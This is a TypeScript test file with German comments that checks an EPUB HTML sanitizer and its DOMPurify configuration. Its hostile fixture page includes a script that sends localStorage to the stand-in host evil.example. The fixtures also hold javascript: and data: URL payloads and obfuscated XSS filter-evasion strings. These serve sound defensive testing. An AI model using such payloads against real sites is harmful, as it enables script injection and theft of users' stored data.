// Tests zur sicheren Darstellung (FR-507, D-19, T-502).
//
// Die Unit-Tests laufen unter Node ohne DOM. Geprüft werden daher
//  - Stufe 1 (scrubHtml) vollständig mit einem Test-EPUB: Skript, Event-Attribut, javascript:,
//    externes Bild, externes Stylesheet, externe Schrift,
//  - die feste DOMPurify-Konfiguration und die Hooks (mit Attrappen für Knoten und DOMPurify),
//  - dass die Bereinigung ohne DOM nicht durchreicht (fail closed).
// Das Verhalten von DOMPurify selbst im Browser ist nicht Gegenstand dieser Tests; es gehört zu den
// E2E-Tests mit WebKit (T-508) und ist hier "nicht gemessen".

import type { Config, UponSanitizeAttributeHookEvent, WindowLike } from 'dompurify';
import createDOMPurify from 'dompurify';
import { describe, expect, it } from 'vitest';
import { localRef } from './resources.ts';
import {
	EPUB_PURIFY_CONFIG,
	FORBIDDEN_TAGS,
	SanitizerUnavailableError,
	createBrowserEpubSanitizer,
	createEpubSanitizer,
	fromDomPurify,
	isAllowedLinkTarget,
	isAllowedUrl,
	scrubHtml,
	type PurifyElement,
	type PurifyLike
} from './sanitize.ts';

const EVIL = 'evil.example';

/** Test-EPUB mit allem, was FR-507 ausschließt. */
const HOSTILE_PAGE = [
	'<div class="book-content"><div class="reading-section">',
	`<script>fetch("https://${EVIL}/steal?k=" + localStorage)</script>`,
	`<script src="https://${EVIL}/x.js"></script>`,
	`<img src="https://${EVIL}/pixel.png" alt="extern">`,
	`<img src="//${EVIL}/pixel2.png" alt="extern">`,
	`<img src="${localRef('Images/ok.png')}" alt="lokal" onerror="alert(1)" onload=alert(2)>`,
	`<p onclick="alert(3)" onmouseover='alert(4)' ONFOCUS=alert(5)>Absatz</p>`,
	'<a href="javascript:alert(6)">js</a>',
	'<a href="  JaVaScRiPt:alert(7)">js2</a>',
	'<a href="jav&#x09;ascript:alert(8)">js3</a>',
	'<a href="java&colon;script:alert(9)">js4</a>',
	'<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data</a>',
	'<a href="https://example.org/ok" target="_blank" kavita-page="2" kavita-part="kap-2">ok</a>',
	`<link rel="stylesheet" href="https://${EVIL}/s.css">`,
	'<style>',
	`@import url("https://${EVIL}/s.css");`,
	`@font-face { font-family: X; src: url(https://${EVIL}/f.woff2) format("woff2"); }`,
	`body { background: url(//${EVIL}/b.png); }`,
	`.ok { background: url(${localRef('Images/ok.png')}); color: red; }`,
	'</style>',
	`<div style="background:url('https://${EVIL}/s.png'); color: blue">Stil</div>`,
	`<iframe src="https://${EVIL}/frame"></iframe>`,
	`<object data="https://${EVIL}/o.swf"><param name="x" value="y"></object>`,
	`<embed src="https://${EVIL}/e.swf">`,
	`<form action="https://${EVIL}/post"><input name="a"><button>Senden</button></form>`,
	`<img srcset="https://${EVIL}/a.png 1x, https://${EVIL}/b.png 2x" src="${localRef('Images/ok.png')}">`,
	`<video poster="https://${EVIL}/p.png" src="https://${EVIL}/v.mp4"></video>`,
	`<svg><script>alert(10)</script><image href="https://${EVIL}/i.svg"/><use href="https://${EVIL}/u.svg#a"/><image href="${localRef('Images/cover.svg')}"/></svg>`,
	'<!-- Kommentar -->',
	'</div></div>'
].join('\n');

/** Attrappe: reicht den Text unverändert durch und merkt sich Konfiguration und Hooks. */
function fakePurify(overrides: Partial<PurifyLike> = {}) {
	const calls: { dirty: string; config: Config }[] = [];
	const hooks: {
		element?: (node: PurifyElement, data: { tagName: string }) => void;
		attribute?: (node: PurifyElement, data: UponSanitizeAttributeHookEvent) => void;
		after?: (node: PurifyElement) => void;
	} = {};
	const purify: PurifyLike = {
		isSupported: true,
		sanitize: (dirty, config) => (calls.push({ dirty, config }), dirty),
		onElement: (hook) => void (hooks.element = hook),
		onAttribute: (hook) => void (hooks.attribute = hook),
		afterAttributes: (hook) => void (hooks.after = hook),
		...overrides
	};
	return { purify, calls, hooks };
}

function fakeElement(name: string, text = '') {
	const attrs = new Map<string, string>([['target', '_blank']]);
	const node = {
		nodeName: name.toUpperCase(),
		textContent: text,
		setAttribute: (k: string, v: string) => void attrs.set(k, v),
		removeAttribute: (k: string) => void attrs.delete(k)
	} satisfies PurifyElement;
	return { node, attrs };
}

const attrEvent = (attrName: string, attrValue: string): UponSanitizeAttributeHookEvent => ({
	attrName,
	attrValue,
	keepAttr: true,
	allowedAttributes: {},
	forceKeepAttr: undefined
});

describe('FR-507: Test-EPUB mit Skript, Event-Attribut und externem Bild', () => {
	const out = scrubHtml(HOSTILE_PAGE);

	it('enthält nach der Bereinigung keine Skripte', () => {
		expect(out).not.toMatch(/<script|<\/script|alert\(|fetch\(|localStorage/i);
	});

	it('enthält keine Event-Attribute', () => {
		expect(out).not.toMatch(/\son[a-z]+\s*=/i);
		expect(out).not.toMatch(/onerror|onload|onclick|onmouseover|onfocus/i);
	});

	it('enthält keine javascript:-Adressen, auch nicht verschleiert', () => {
		expect(out).not.toMatch(/javascript:/i);
		expect(out).not.toMatch(/java\s*script/i);
		expect(out).not.toContain('data:text/html');
	});

	it('enthält keine fremde Adresse für Bilder, Stylesheets, Schriften, Rahmen oder Formulare', () => {
		expect(out).not.toContain(EVIL);
		expect(out).not.toMatch(/<(link|iframe|object|embed|form|input|button|video)\b/i);
		expect(out).not.toMatch(/@import|srcset|poster=/i);
	});

	it('behält Inhalt, lokale Verweise und die Kavita-Link-Attribute', () => {
		expect(out).toContain('<p>Absatz</p>');
		expect(out).toContain(`src="${localRef('Images/ok.png')}"`);
		expect(out).toContain(`url(${localRef('Images/ok.png')})`);
		expect(out).toContain('color: red');
		expect(out).toContain('kavita-page="2" kavita-part="kap-2"');
		expect(out).toContain('href="https://example.org/ok"');
		expect(out).toContain(`<image href="${localRef('Images/cover.svg')}"/>`);
		expect(out).not.toContain('<!--');
	});

	it('entfernt style-Attribute nicht, sondern nur ihre fremden Adressen', () => {
		expect(out).toMatch(/<div style="background:none; color: blue">Stil<\/div>/);
	});

	it('lässt sich nicht durch Verschleierung umgehen', () => {
		const tricks = [
			'<img src=x onerror=alert(1)//>',
			'<IMG SRC="jav&#97;script:alert(1)">',
			'<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
			'<img src="x" ONERROR\n=\nalert(1)>',
			'<style>a{background:\\75rl(https://evil.example/x.png)}</style>',
			'<style>@IMPORT "https://evil.example/x.css";</style>',
			'<div style="background:image-set(\'https://evil.example/a.png\' 1x)">x</div>',
			'<scr<script>ipt>alert(1)</scr</script>ipt>'
		];
		for (const trick of tricks) {
			const result = scrubHtml(trick);
			expect(result, trick).not.toMatch(/onerror|javascript:|evil\.example|<script/i);
			expect(result, trick).not.toMatch(/@import/i);
		}
	});
});

describe('Adressregeln', () => {
	it('erlauben bei Links nur Fragmente, http(s) und mailto', () => {
		for (const ok of [
			'#kap-1',
			'https://example.org/a',
			'http://example.org',
			'mailto:a@example.org'
		]) {
			expect(isAllowedLinkTarget(ok), ok).toBe(true);
		}
		for (const bad of [
			'javascript:void(0)',
			'kapitel.xhtml',
			'data:text/html,x',
			'ftp://x',
			'//x.test',
			''
		]) {
			expect(isAllowedLinkTarget(bad), bad).toBe(false);
		}
	});

	it('erlauben für Ressourcen nur lokale Verweise, Fragmente und data:-Bilder und -Schriften', () => {
		expect(isAllowedUrl('img', 'src', localRef('a.png'))).toBe(true);
		expect(isAllowedUrl('img', 'src', 'https://example.org/a.png')).toBe(false);
		expect(isAllowedUrl('a', 'href', 'https://example.org/a')).toBe(true);
		expect(isAllowedUrl('a', 'xlink:href', 'https://example.org/a')).toBe(false);
		expect(isAllowedUrl('img', 'src', 'data:image/svg+xml;base64,AAAA')).toBe(false);
	});
});

describe('DOMPurify-Konfiguration (D-19)', () => {
	it('verbietet Skript-, Lade- und Formularelemente', () => {
		for (const tag of [
			'script',
			'iframe',
			'object',
			'embed',
			'link',
			'form',
			'video',
			'foreignobject'
		]) {
			expect(FORBIDDEN_TAGS, tag).toContain(tag);
			expect(EPUB_PURIFY_CONFIG.FORBID_TAGS, tag).toContain(tag);
		}
	});

	it('verbietet srcset und weitere ladende Attribute, data-*-Attribute und unbekannte Protokolle', () => {
		expect(EPUB_PURIFY_CONFIG.FORBID_ATTR).toEqual(
			expect.arrayContaining(['srcset', 'poster', 'formaction'])
		);
		expect(EPUB_PURIFY_CONFIG.ALLOW_DATA_ATTR).toBe(false);
		expect(EPUB_PURIFY_CONFIG.ALLOW_UNKNOWN_PROTOCOLS).toBe(false);
	});

	it('erlaubt die Kavita-Link-Attribute und behält führendes <style> (FORCE_BODY)', () => {
		expect(EPUB_PURIFY_CONFIG.ADD_ATTR).toEqual(['kavita-page', 'kavita-part']);
		expect(EPUB_PURIFY_CONFIG.FORCE_BODY).toBe(true);
	});

	it('lässt als Adresse nur lokale Verweise, Fragmente, http(s), mailto und data: durch', () => {
		const re = EPUB_PURIFY_CONFIG.ALLOWED_URI_REGEXP as RegExp;
		for (const ok of [localRef('a.png'), '#x', 'https://example.org', 'mailto:a@b.c']) {
			expect(re.test(ok), ok).toBe(true);
		}
		for (const bad of [
			'javascript:alert(1)',
			'vbscript:x',
			'file:///etc/passwd',
			'blob:https://x/1'
		]) {
			expect(re.test(bad), bad).toBe(false);
		}
	});

	it('gibt keinen Trusted-Types- oder DOM-Rückgabewert zurück', () => {
		expect(EPUB_PURIFY_CONFIG.RETURN_DOM).toBe(false);
		expect(EPUB_PURIFY_CONFIG.RETURN_DOM_FRAGMENT).toBe(false);
		expect(EPUB_PURIFY_CONFIG.RETURN_TRUSTED_TYPE).toBe(false);
	});
});

describe('createEpubSanitizer', () => {
	it('schaltet Stufe 1 vor DOMPurify und übergibt die feste Konfiguration', () => {
		const { purify, calls } = fakePurify();
		const sanitize = createEpubSanitizer(purify);
		const out = sanitize(HOSTILE_PAGE);
		expect(calls).toHaveLength(1);
		expect(calls[0]?.config).toBe(EPUB_PURIFY_CONFIG);
		expect(calls[0]?.dirty).toBe(scrubHtml(HOSTILE_PAGE));
		expect(out).not.toMatch(/<script|onerror|javascript:|evil\.example/i);
	});

	it('wirft ohne DOM, statt ungeprüft durchzureichen (fail closed)', () => {
		const { purify } = fakePurify({ isSupported: false });
		expect(() => createEpubSanitizer(purify)).toThrow(SanitizerUnavailableError);
	});

	it('scheitert mit echtem DOMPurify ohne DOM (isSupported ist false)', () => {
		const bare = createDOMPurify({} as WindowLike);
		expect(bare.isSupported).toBe(false);
		expect(() => createEpubSanitizer(fromDomPurify(bare))).toThrow(SanitizerUnavailableError);
		expect(() => createBrowserEpubSanitizer({} as WindowLike)).toThrow(SanitizerUnavailableError);
	});

	describe('Hooks', () => {
		const hooks = () => {
			const { purify, hooks: h } = fakePurify();
			createEpubSanitizer(purify);
			return h as Required<typeof h>;
		};

		it('bereinigen den Inhalt von <style> (auch SVG)', () => {
			const { element } = hooks();
			const style = fakeElement(
				'style',
				`@import "https://${EVIL}/a.css"; a{background:url(https://${EVIL}/b.png)}`
			);
			element(style.node, { tagName: 'STYLE' });
			expect(style.node.textContent).not.toContain(EVIL);
			expect(style.node.textContent).not.toContain('@import');
			const other = fakeElement('p', `url(https://${EVIL}/x)`);
			element(other.node, { tagName: 'p' });
			expect(other.node.textContent).toContain(EVIL); // nur <style> wird angefasst
		});

		it('entfernen Event-Attribute und unerlaubte Adressen, lassen erlaubte stehen', () => {
			const { attribute } = hooks();
			const img = fakeElement('img').node;
			const check = (tag: PurifyElement, name: string, value: string) => {
				const event = attrEvent(name, value);
				attribute(tag, event);
				return event;
			};
			expect(check(img, 'onerror', 'alert(1)').keepAttr).toBe(false);
			expect(check(img, 'src', `https://${EVIL}/p.png`).keepAttr).toBe(false);
			expect(check(img, 'src', 'javascript:alert(1)').keepAttr).toBe(false);
			expect(check(img, 'src', localRef('a.png')).keepAttr).toBe(true);
			const link = fakeElement('a').node;
			expect(check(link, 'href', 'javascript:void(0)').keepAttr).toBe(false);
			expect(check(link, 'href', 'https://example.org/').keepAttr).toBe(true);
			expect(check(link, 'kavita-page', '3').keepAttr).toBe(true);
		});

		it('bereinigen style-Attribute', () => {
			const { attribute } = hooks();
			const event = attrEvent('style', `background:url(https://${EVIL}/s.png); color: red`);
			attribute(fakeElement('div').node, event);
			expect(event.attrValue).toBe('background:none; color: red');
			expect(event.keepAttr).toBe(true);
		});

		it('setzen rel an Links und entfernen target', () => {
			const { after } = hooks();
			const link = fakeElement('a');
			after(link.node);
			expect(link.attrs.get('rel')).toBe('noopener noreferrer');
			expect(link.attrs.has('target')).toBe(false);
			const para = fakeElement('p');
			after(para.node);
			expect(para.attrs.has('rel')).toBe(false);
			expect(para.attrs.get('target')).toBe('_blank');
		});
	});
});
